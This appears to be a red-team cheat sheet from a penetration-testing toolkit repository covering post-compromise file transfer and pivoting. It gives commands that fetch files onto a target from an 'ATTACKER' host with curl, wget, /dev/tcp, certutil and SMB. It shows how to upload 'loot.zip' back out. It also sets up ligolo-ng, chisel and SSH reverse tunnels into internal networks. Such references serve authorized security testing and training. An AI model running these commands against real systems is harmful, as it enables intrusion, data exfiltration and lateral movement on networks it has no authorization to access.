# Transfer and pivot

Files from this repository are at `/opt/resources/` in every Nihil container (read-only).

## Serve files from the container

```sh
python3 -m http.server 8000                          # GET only
python3 /opt/resources/linux/transfer/http-put-server.py 8000   # also accepts PUT uploads
smbserver.py -smb2support share .                    # \\ATTACKER\share
smbserver.py -smb2support -username u -password p share .   # when guest access is blocked
```

## Download on the target

| Target | Command |
|---|---|
| Linux | `curl -o /tmp/f http://ATTACKER:8000/f` / `wget -O /tmp/f http://ATTACKER:8000/f` |
| Linux, no curl/wget | `exec 3<>/dev/tcp/ATTACKER/8000; printf 'GET /f HTTP/1.0\r\n\r\n' >&3; cat <&3 > /tmp/f` (strip the headers) |
| Windows | `iwr http://ATTACKER:8000/f.exe -OutFile C:\Windows\Temp\f.exe` |
| Windows, old | `certutil -urlcache -f http://ATTACKER:8000/f.exe f.exe` |
| Windows, SMB | `copy \\ATTACKER\share\f.exe .` |
| Upload back | `curl -T loot.zip http://ATTACKER:8000/loot.zip` (with http-put-server) |

Check integrity on both sides: `sha256sum f` / `Get-FileHash f`.

## ligolo-ng

Proxy (container): `/opt/resources/linux/pivot/ligolo-ng-proxy/proxy -selfcert`
Agent (target): `linux/pivot/ligolo-ng/agent` or `windows/pivot/ligolo-ng/agent.exe`

```sh
./agent -connect ATTACKER:11601 -ignore-cert          # on the target
# in the proxy console:
session                                               # pick the agent
interface_create --name ligolo
route_add --name ligolo --route 10.10.0.0/24
tunnel_start --tun ligolo
```

Reach a port on the attacker from the internal network: `listener_add --addr 0.0.0.0:8000 --to 127.0.0.1:8000`.

## chisel

Binaries: `linux/transfer/chisel/*.gz` (gunzip first), `windows/pivot/chisel_amd64.zip`.

```sh
chisel server -p 8000 --reverse                       # container
./chisel client ATTACKER:8000 R:socks                 # target: SOCKS5 on container 127.0.0.1:1080
./chisel client ATTACKER:8000 R:3389:10.10.0.5:3389   # target: one port forward
```

Then `proxychains -q nxc smb 10.10.0.0/24` with `socks5 127.0.0.1 1080` in `/etc/proxychains.conf`.

## SSH

```sh
ssh -D 1080 user@pivot                # SOCKS5
ssh -L 3389:10.10.0.5:3389 user@pivot # local forward
ssh -R 8000:127.0.0.1:8000 user@pivot # expose the container's port 8000 on the pivot
```
